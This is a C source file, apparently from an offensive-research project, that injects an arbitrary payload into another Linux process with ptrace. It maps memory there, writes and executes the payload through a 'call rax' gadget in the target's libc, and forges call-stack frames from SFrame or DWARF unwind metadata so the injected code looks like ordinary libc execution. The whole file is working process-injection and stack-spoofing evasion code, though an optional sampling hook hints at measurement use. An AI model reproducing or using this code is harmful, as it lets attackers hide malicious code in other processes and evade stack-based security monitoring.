#include "remote/remote_inject.h"

#include "remote/remote_elf.h"
#include "remote/remote_internal.h"
#include "remote/remote_process.h"
#include "unwind/eh_frame_resolver.h"
#include "unwind/sframe_resolver.h"

#include "core/diagnostic.h"
#include "core/image.h"
#include "synthetic/donors.h"
#include "synthetic/plan.h"

#include <errno.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <unistd.h>

#ifndef X86_EFLAGS_TF
#define X86_EFLAGS_TF (1UL << 8)
#endif
#ifndef X86_EFLAGS_RF
#define X86_EFLAGS_RF (1UL << 16)
#endif

#define MAX_PAYLOAD_SIZE (1024U * 1024U)

static int load_payload(const char *path, unsigned char **bytes,
                        size_t *size) {
    flat_image_source_t source = FLAT_IMAGE_SOURCE_INIT;
    unsigned char *buffer = NULL;
    int saved_errno;

    *bytes = NULL;
    *size = 0;
    if (!flat_image_source_open(&source, path, MAX_PAYLOAD_SIZE))
        return 0;
    buffer = malloc(source.size);
    if (buffer == NULL)
        goto failure;
    if (!flat_image_source_read(&source, buffer, source.size))
        goto failure;
    *size = source.size;
    if (!flat_image_source_close(&source))
        goto failure;
    *bytes = buffer;
    return 1;

failure:
    saved_errno = errno;
    (void)flat_image_source_close(&source);
    free(buffer);
    *size = 0;
    errno = saved_errno;
    return 0;
}

static void describe_remote_syscall_failure(
    char *buffer, size_t size, const char *operation,
    const remote_syscall_stop_t *stop) {
    char signal_number[24];
    char ptrace_event[24];
    char signal_code[24];
    char instruction_pointer[32];
    char accumulator[32];
    char original_accumulator[32];

    if (stop->status_available) {
        (void)snprintf(signal_number, sizeof(signal_number), "%d",
                       stop->signal_number);
        (void)snprintf(ptrace_event, sizeof(ptrace_event), "%u",
                       stop->ptrace_event);
    } else {
        (void)snprintf(signal_number, sizeof(signal_number), "unavailable");
        (void)snprintf(ptrace_event, sizeof(ptrace_event), "unavailable");
    }
    if (stop->siginfo_available)
        (void)snprintf(signal_code, sizeof(signal_code), "%d",
                       stop->signal_code);
    else
        (void)snprintf(signal_code, sizeof(signal_code), "unavailable");
    if (stop->registers_available) {
        (void)snprintf(instruction_pointer, sizeof(instruction_pointer),
                       "%#lx", (unsigned long)stop->instruction_pointer);
        (void)snprintf(accumulator, sizeof(accumulator), "%#lx",
                       stop->accumulator);
        (void)snprintf(original_accumulator,
                       sizeof(original_accumulator), "%#lx",
                       stop->original_accumulator);
    } else {
        (void)snprintf(instruction_pointer, sizeof(instruction_pointer),
                       "unavailable");
        (void)snprintf(accumulator, sizeof(accumulator), "unavailable");
        (void)snprintf(original_accumulator,
                       sizeof(original_accumulator), "unavailable");
    }

    backstitch_diagnostic_set(buffer, size,
                              "remote %s stop mismatch (signal=%s event=%s "
                              "si_code=%s rip=%s expected=%#lx rax=%s orig_rax=%s)",
                              operation, signal_number, ptrace_event, signal_code,
                              instruction_pointer,
                              (unsigned long)stop->expected_instruction_pointer,
                              accumulator, original_accumulator);
}

static int align_size(size_t value, size_t alignment, size_t *aligned) {
    size_t remainder;

    if (alignment == 0) {
        errno = EINVAL;
        return 0;
    }
    remainder = value % alignment;
    if (remainder == 0) {
        *aligned = value;
        return 1;
    }
    if (value > SIZE_MAX - (alignment - remainder)) {
        errno = EOVERFLOW;
        return 0;
    }
    *aligned = value + alignment - remainder;
    return 1;
}

typedef struct remote_donor_query {
    const remote_elf_image_t *image;
    const sframe_resolver_t *sframe;
    const eh_frame_resolver_t *eh_frame;
    spoof_unwind_format_t unwind_format;
} remote_donor_query_t;

static int donor_lookup_is_skippable(int error) {
    return error == ENOENT || error == ENOTSUP || error == EOVERFLOW;
}

static uintptr_t remote_compatible_pc(
    const remote_donor_query_t *query, uintptr_t start, uintptr_t end) {
    if (query->unwind_format == SPOOF_UNWIND_SFRAME) {
        return sframe_resolver_find_compatible_frame_pc(query->sframe,
                                                        start, end);
    }
    return eh_frame_resolver_find_compatible_frame_pc(query->eh_frame,
                                                      start, end);
}

static int query_remote_donor(void *context, const char *name,
                              uintptr_t *return_pc) {
    const remote_donor_query_t *query = context;
    remote_elf_symbol_extent_t function;
    uintptr_t end;
    uintptr_t pc;

    if (query == NULL || query->image == NULL || name == NULL ||
        return_pc == NULL) {
        errno = EINVAL;
        return -1;
    }
    if (!remote_elf_lookup_function(query->image, name, &function))
        return donor_lookup_is_skippable(errno) ? 0 : -1;
    if (function.size > UINTPTR_MAX - function.address) {
        errno = EOVERFLOW;
        return 0;
    }
    end = function.address + function.size;
    pc = remote_compatible_pc(query, function.address, end);
    if (pc == 0)
        return 0;
    *return_pc = pc;
    return 1;
}

static int prepare_remote_roots(
    const remote_native_tail_snapshot_t *tail, const process_maps_t *maps,
    const remote_elf_image_t *image, const remote_donor_query_t *query,
    uintptr_t roots[SYNTHETIC_PLAN_MAX_ROOTS], size_t *root_count) {
    uintptr_t selected[SYNTHETIC_PLAN_MAX_ROOTS];

    if (tail == NULL || maps == NULL || image == NULL || query == NULL ||
        roots == NULL || root_count == NULL || tail->count == 0 ||
        tail->count > SYNTHETIC_PLAN_MAX_ROOTS ||
        tail->records[tail->count - 1U].next_rbp != 0) {
        errno = EINVAL;
        return 0;
    }

    for (size_t i = 0; i < tail->count; i++) {
        uintptr_t pc = tail->records[i].return_pc;

        if (i + 1U < tail->count) {
            const process_mapping_t *mapping;

            if (pc == UINTPTR_MAX) {
                errno = ENOTSUP;
                return 0;
            }
            mapping = process_maps_find(maps, pc);
            if (!process_mapping_matches_file_id(mapping, &image->file) ||
                remote_compatible_pc(query, pc, pc + 1U) != pc) {
                errno = ENOTSUP;
                return 0;
            }
        }
        selected[i] = pc;
    }
    memcpy(roots, selected, tail->count * sizeof(selected[0]));
    *root_count = tail->count;
    return 1;
}

int remote_inject_spoof(const remote_inject_request_t *request,
                        remote_inject_result_t *result, char *error,
                        size_t error_size) {
    injection_state_t state = {0};
    process_maps_t maps = {0};
    spoof_config_t config = {0};
    remote_elf_image_t remote_libc = {0};
    remote_donor_query_t donor_query = {0};
    remote_native_tail_snapshot_t native_tail = {0};
    sframe_resolver_t sframe_resolver = SFRAME_RESOLVER_INIT;
    eh_frame_resolver_t eh_frame_resolver = EH_FRAME_RESOLVER_INIT;
    synthetic_plan_t synthetic_plan = {0};
    remote_sample_view_t sample_view = {0};
    struct user_regs_struct call_registers;
    struct user_regs_struct trap_registers;
    unsigned char *payload = NULL;
    unsigned char gadget_bytes[2];
    unsigned char bridge_byte;
    unsigned char synthetic_bytes[SYNTHETIC_PLAN_MAX_LAYOUT_SIZE];
    uintptr_t donors[SYNTHETIC_PLAN_MAX_DONORS];
    uintptr_t roots[SYNTHETIC_PLAN_MAX_ROOTS];
    size_t payload_size = 0;
    size_t page_size;
    size_t code_size;
    size_t data_size;
    size_t guard_size = 0;
    size_t workspace_mapping_size = 0;
    size_t donor_count = 0;
    size_t root_count = 0;
    uintptr_t remote_target;
    uintptr_t remote_bridge;
    uintptr_t remote_gadget;
    uintptr_t tail_rbp;
    uintptr_t config_address;
    uintptr_t guard_address = 0;
    uintptr_t synthetic_workspace = 0;
    uintptr_t stack_workspace_top;
    uintptr_t completion_rip;
    long page_size_long;
    long syscall_result;
    pid_t leader_tid;
    const char *image_path;
    spoof_technique_t technique;
    spoof_unwind_format_t unwind_format;
    remote_sample_fn sample;
    void *sample_context;
    int operation_ok = 0;
    int cleanup_ok;
    int saved_errno = 0;

    if (request == NULL || result == NULL ||
        request->image_path == NULL || request->leader_tid <= 1 ||
        request->leader_tid == getpid() ||
        (request->technique != SPOOF_TECHNIQUE_DESYNC &&
         request->technique != SPOOF_TECHNIQUE_SYNTHETIC) ||
        (request->unwind_format != SPOOF_UNWIND_SFRAME &&
         request->unwind_format != SPOOF_UNWIND_DWARF)) {
        errno = EINVAL;
        return 0;
    }
    leader_tid = request->leader_tid;
    image_path = request->image_path;
    technique = request->technique;
    unwind_format = request->unwind_format;
    sample = request->sample;
    sample_context = request->sample_context;
    state.tid = leader_tid;
    memset(result, 0, sizeof(*result));
    backstitch_diagnostic_clear(error, error_size);

    if (!load_payload(image_path, &payload, &payload_size)) {
        backstitch_diagnostic_set(error, error_size,
                                  "cannot read flat payload image");
        goto out;
    }
    if (!remote_target_status_compatible(leader_tid, error, error_size))
        goto out;

    if (!ptrace_target_seize(&state)) {
        backstitch_diagnostic_set(error, error_size,
                                  "cannot seize and stop target");
        goto out;
    }
    if (!remote_target_status_compatible(leader_tid, error, error_size))
        goto out;
    if (!ptrace_shadow_stack_disabled(leader_tid)) {
        backstitch_diagnostic_set(error, error_size,
                                  "target shadow-stack state is unsupported");
        goto out;
    }
    if (!ptrace_syscall_user_dispatch_disabled(leader_tid)) {
        backstitch_diagnostic_set(
            error, error_size,
            "target syscall-user-dispatch state is unsupported");
        goto out;
    }
    if (!ptrace_wait_for_safe_syscall_exit(&state)) {
        backstitch_diagnostic_set(
            error, error_size,
            "no stable syscall-exit rendezvous before timeout");
        goto out;
    }
    if (!ptrace_context_save(&state) ||
        !ptrace_signal_delivery_block(&state) ||
        !ptrace_debug_registers_disable(&state)) {
        backstitch_diagnostic_set(error, error_size,
                                  "cannot isolate target thread state");
        goto out;
    }
    if (!process_maps_read(leader_tid, &maps)) {
        backstitch_diagnostic_set(error, error_size,
                                  "cannot read the target memory map");
        goto out;
    }
    if (!remote_elf_find_libc(leader_tid, &maps, &remote_libc, error,
                              error_size))
        goto out;

    remote_target = remote_libc.nanosleep_pc;
    if (unwind_format == SPOOF_UNWIND_SFRAME) {
        sframe_image_view_t view = {
            .sframe_address = remote_libc.sframe_address,
            .sframe_size = remote_libc.sframe_size,
            .executable_ranges = remote_libc.executable,
            .executable_range_count = remote_libc.executable_count,
            .read = remote_elf_read,
            .read_context = &remote_libc,
        };

        if (remote_libc.sframe_address == 0 ||
            remote_libc.sframe_size == 0) {
            errno = ENOTSUP;
            backstitch_diagnostic_set(error, error_size,
                                      "target libc has no PT_GNU_SFRAME metadata");
            goto out;
        }
        if (!sframe_resolver_open(&sframe_resolver, &view, error,
                                  error_size))
            goto out;
        remote_bridge = sframe_resolver_find_bridge(&sframe_resolver,
                                                    remote_target);
    } else {
        eh_frame_image_view_t view = {
            .eh_frame_header_address =
                remote_libc.eh_frame_header_address,
            .eh_frame_header_size = remote_libc.eh_frame_header_size,
            .executable_ranges = remote_libc.executable,
            .executable_range_count = remote_libc.executable_count,
            .read = remote_elf_read,
            .read_context = &remote_libc,
        };

        if (remote_libc.eh_frame_header_address == 0 ||
            remote_libc.eh_frame_header_size == 0) {
            errno = ENOTSUP;
            backstitch_diagnostic_set(
                error, error_size,
                "target libc has no PT_GNU_EH_FRAME metadata");
            goto out;
        }
        if (!eh_frame_resolver_open(&eh_frame_resolver, &view, error,
                                    error_size))
            goto out;
        remote_bridge = eh_frame_resolver_find_bridge(&eh_frame_resolver,
                                                      remote_target);
    }
    if (remote_bridge == 0) {
        errno = ENOTSUP;
        backstitch_diagnostic_set(error, error_size,
                                  "target libc has no compatible %s bridge",
                                  unwind_format == SPOOF_UNWIND_SFRAME
                                      ? "SFrame"
                                      : "DWARF");
        goto out;
    }
    remote_gadget = unwind_format == SPOOF_UNWIND_SFRAME
                        ? sframe_resolver_find_call_rax(
                              &sframe_resolver, remote_target,
                              remote_bridge)
                        : eh_frame_resolver_find_call_rax(
                              &eh_frame_resolver, remote_target,
                              remote_bridge);
    if (remote_gadget == 0) {
        errno = ENOTSUP;
        backstitch_diagnostic_set(
            error, error_size,
            "target libc has no compatible call-RAX instruction");
        goto out;
    }
    if (!remote_elf_read(&remote_libc, remote_gadget, gadget_bytes,
                         sizeof(gadget_bytes)) ||
        !remote_elf_read(&remote_libc, remote_bridge, &bridge_byte,
                         sizeof(bridge_byte)) ||
        gadget_bytes[0] != 0xff || gadget_bytes[1] != 0xd0 ||
        bridge_byte != 0xc3) {
        errno = ENOEXEC;
        backstitch_diagnostic_set(error, error_size,
                                  "target libc sites changed during inspection");
        goto out;
    }
    if (!remote_native_tail_snapshot_find(
            leader_tid, &maps, &state.context.registers,
            &remote_libc.file, &native_tail)) {
        backstitch_diagnostic_set(
            error, error_size,
            "target lacks a usable file-backed native RBP tail");
        goto out;
    }
    tail_rbp = native_tail.root_rbp;

    if (technique == SPOOF_TECHNIQUE_SYNTHETIC) {
        donor_query = (remote_donor_query_t){
            .image = &remote_libc,
            .sframe = &sframe_resolver,
            .eh_frame = &eh_frame_resolver,
            .unwind_format = unwind_format,
        };

        if (!synthetic_donors_collect(query_remote_donor, &donor_query, donors,
                                      &donor_count)) {
            backstitch_diagnostic_set(
                error, error_size,
                "target libc has too few compatible Synthetic donors");
            goto out;
        }
        if (!prepare_remote_roots(&native_tail, &maps, &remote_libc,
                                  &donor_query, roots, &root_count)) {
            backstitch_diagnostic_set(
                error, error_size,
                "target native tail is not relocatable under selected metadata");
            goto out;
        }
    }

    page_size_long = sysconf(_SC_PAGESIZE);
    if (page_size_long <= 0) {
        errno = ENOTSUP;
        goto out;
    }
    page_size = (size_t)page_size_long;
    data_size = page_size;
    if (!align_size(payload_size, page_size, &code_size)) {
        errno = EOVERFLOW;
        goto out;
    }
    if (technique == SPOOF_TECHNIQUE_SYNTHETIC) {
        guard_size = page_size;
        if (!align_size(SYNTHETIC_PLAN_WORKSPACE_SIZE, page_size,
                        &workspace_mapping_size)) {
            errno = EOVERFLOW;
            goto out;
        }
    }
    if (code_size > SIZE_MAX - data_size ||
        code_size + data_size > SIZE_MAX - guard_size ||
        code_size + data_size + guard_size >
            SIZE_MAX - workspace_mapping_size) {
        errno = EOVERFLOW;
        goto out;
    }
    state.mapping_size = code_size + data_size + guard_size +
                         workspace_mapping_size;

    if (!ptrace_remote_syscall(&state, SYS_mmap, 0, state.mapping_size,
                               PROT_READ | PROT_WRITE,
                               MAP_PRIVATE | MAP_ANONYMOUS, (uintptr_t)-1, 0,
                               &syscall_result)) {
        if (state.syscall_stop.instruction_completed &&
            !remote_syscall_result_failed(
                (long)state.syscall_stop.accumulator)) {
            state.mapping = state.syscall_stop.accumulator;
            state.mapping_live = 1;
        }
        describe_remote_syscall_failure(error, error_size, "mmap",
                                        &state.syscall_stop);
        goto out;
    }
    if (remote_syscall_result_failed(syscall_result)) {
        errno = (int)-syscall_result;
        backstitch_diagnostic_set(error, error_size, "remote mmap failed");
        goto out;
    }
    state.mapping = (uintptr_t)syscall_result;
    state.mapping_live = 1;
    if (state.mapping > UINTPTR_MAX - state.mapping_size) {
        errno = EOVERFLOW;
        goto out;
    }

    config_address = state.mapping + code_size;
    if (technique == SPOOF_TECHNIQUE_SYNTHETIC) {
        size_t layout_offset;

        guard_address = config_address + data_size;
        synthetic_workspace = guard_address + guard_size;
        if (!synthetic_plan_build(
                &synthetic_plan, synthetic_workspace,
                SYNTHETIC_PLAN_WORKSPACE_SIZE, donors, donor_count, roots,
                root_count)) {
            backstitch_diagnostic_set(error, error_size,
                                      "cannot lay out remote Synthetic workspace");
            goto out;
        }
        layout_offset =
            (size_t)(synthetic_plan.layout_address - synthetic_workspace);
        if (layout_offset > SYNTHETIC_PLAN_WORKSPACE_SIZE ||
            synthetic_plan.layout_size >
                SYNTHETIC_PLAN_WORKSPACE_SIZE - layout_offset ||
            !synthetic_plan_materialize(&synthetic_plan, synthetic_bytes,
                                        sizeof(synthetic_bytes))) {
            backstitch_diagnostic_set(
                error, error_size,
                "cannot materialize remote Synthetic workspace");
            goto out;
        }
    }
    completion_rip = remote_gadget + 2;
    spoof_config_init(&config, technique, remote_target, remote_bridge);
    if (technique == SPOOF_TECHNIQUE_SYNTHETIC) {
        config.synthetic_rsp = synthetic_plan.synthetic_rsp;
        config.synthetic_rbp = synthetic_plan.synthetic_rbp;
    }
    if (!remote_memory_write(leader_tid, state.mapping, payload,
                             payload_size) ||
        !remote_memory_write(leader_tid, config_address, &config,
                             sizeof(config)) ||
        (technique == SPOOF_TECHNIQUE_SYNTHETIC &&
         !remote_memory_write(leader_tid, synthetic_plan.layout_address,
                              synthetic_bytes,
                              synthetic_plan.layout_size))) {
        backstitch_diagnostic_set(error, error_size,
                                  "cannot copy payload state into target");
        goto out;
    }
    if (!ptrace_remote_syscall(&state, SYS_mprotect, state.mapping, code_size,
                               PROT_READ | PROT_EXEC, 0, 0, 0,
                               &syscall_result)) {
        describe_remote_syscall_failure(error, error_size, "mprotect",
                                        &state.syscall_stop);
        goto out;
    }
    if (remote_syscall_result_failed(syscall_result)) {
        errno = (int)-syscall_result;
        backstitch_diagnostic_set(error, error_size, "remote mprotect failed");
        goto out;
    }
    if (technique == SPOOF_TECHNIQUE_SYNTHETIC) {
        if (!ptrace_remote_syscall(&state, SYS_mprotect, guard_address,
                                   guard_size, PROT_NONE, 0, 0, 0,
                                   &syscall_result)) {
            describe_remote_syscall_failure(error, error_size,
                                            "guard mprotect",
                                            &state.syscall_stop);
            goto out;
        }
        if (remote_syscall_result_failed(syscall_result)) {
            errno = (int)-syscall_result;
            backstitch_diagnostic_set(error, error_size,
                                      "remote guard mprotect failed");
            goto out;
        }
    }
    if (sample != NULL) {
        sample_view = (remote_sample_view_t){
            .tid = leader_tid,
            .technique = technique,
            .payload_rx_base = state.mapping,
            .payload_rx_size = code_size,
            .synthetic_workspace_base =
                technique == SPOOF_TECHNIQUE_SYNTHETIC
                    ? synthetic_workspace
                    : 0,
            .synthetic_workspace_size =
                technique == SPOOF_TECHNIQUE_SYNTHETIC
                    ? SYNTHETIC_PLAN_WORKSPACE_SIZE
                    : 0,
            .synthetic_plan =
                technique == SPOOF_TECHNIQUE_SYNTHETIC
                    ? &synthetic_plan
                    : NULL,
        };
    }
    if (!ptrace_stack_workspace_prepare(&state, &maps,
                                        &stack_workspace_top)) {
        backstitch_diagnostic_set(
            error, error_size,
            "target stack has no safe native scratch workspace");
        goto out;
    }

    call_registers = state.context.registers;
    call_registers.rax = state.mapping;
    call_registers.rdi = config_address;
    call_registers.rbp = tail_rbp;
    call_registers.rsp = stack_workspace_top;
    call_registers.rip = remote_gadget;
    call_registers.orig_rax = (unsigned long)-1;
    call_registers.eflags &= ~(X86_EFLAGS_TF | X86_EFLAGS_RF);
    if ((call_registers.rsp & (REMOTE_STACK_ALIGNMENT - 1U)) != 0 ||
        !ptrace_completion_breakpoint_arm(&state, completion_rip) ||
        !ptrace_registers_set(leader_tid, &call_registers)) {
        backstitch_diagnostic_set(
            error, error_size,
            "cannot enter payload on the native stack workspace");
        goto out;
    }
    state.stack_workspace_active = 1;
    if ((sample == NULL &&
         !ptrace_run_to_completion(&state, completion_rip,
                                   &trap_registers)) ||
        (sample != NULL &&
         !ptrace_run_and_sample(&state, completion_rip, &sample_view,
                                sample, sample_context,
                                &trap_registers))) {
        backstitch_diagnostic_set(
            error, error_size,
            "payload did not reach its exact file-backed completion breakpoint");
        goto out;
    }
    result->payload_return = trap_registers.rax;
    result->payload_address = state.mapping;
    result->payload_size = payload_size;
    result->code_size = code_size;
    result->call_return = completion_rip;
    result->tail_rbp = tail_rbp;
    result->synthetic_workspace = synthetic_workspace;
    result->synthetic_workspace_size =
        technique == SPOOF_TECHNIQUE_SYNTHETIC
            ? SYNTHETIC_PLAN_WORKSPACE_SIZE
            : 0;
    result->synthetic_plan = synthetic_plan;
    if (!remote_memory_read(leader_tid, config_address, &result->config,
                            sizeof(result->config))) {
        backstitch_diagnostic_set(error, error_size,
                                  "cannot read remote payload result");
        goto out;
    }
    if (!spoof_run_completed(&result->config, result->payload_return)) {
        errno = EPROTO;
        backstitch_diagnostic_set(error, error_size,
                                  "remote payload returned an unexpected result");
        goto out;
    }
    operation_ok = 1;

out:
    saved_errno = operation_ok ? 0 : errno;
    cleanup_ok =
        ptrace_restore_and_detach(&state, &result->context_restored);
    if (!cleanup_ok) {
        operation_ok = 0;
        backstitch_diagnostic_set(error, error_size,
                                  "target cleanup/context restoration failed");
        saved_errno = errno != 0 ? errno : EIO;
    }
    free(state.context.xstate);
    free(state.stack_backup);
    free(payload);
    sframe_resolver_close(&sframe_resolver);
    eh_frame_resolver_close(&eh_frame_resolver);
    process_maps_destroy(&maps);
    errno = saved_errno;
    return operation_ok && cleanup_ok;
}
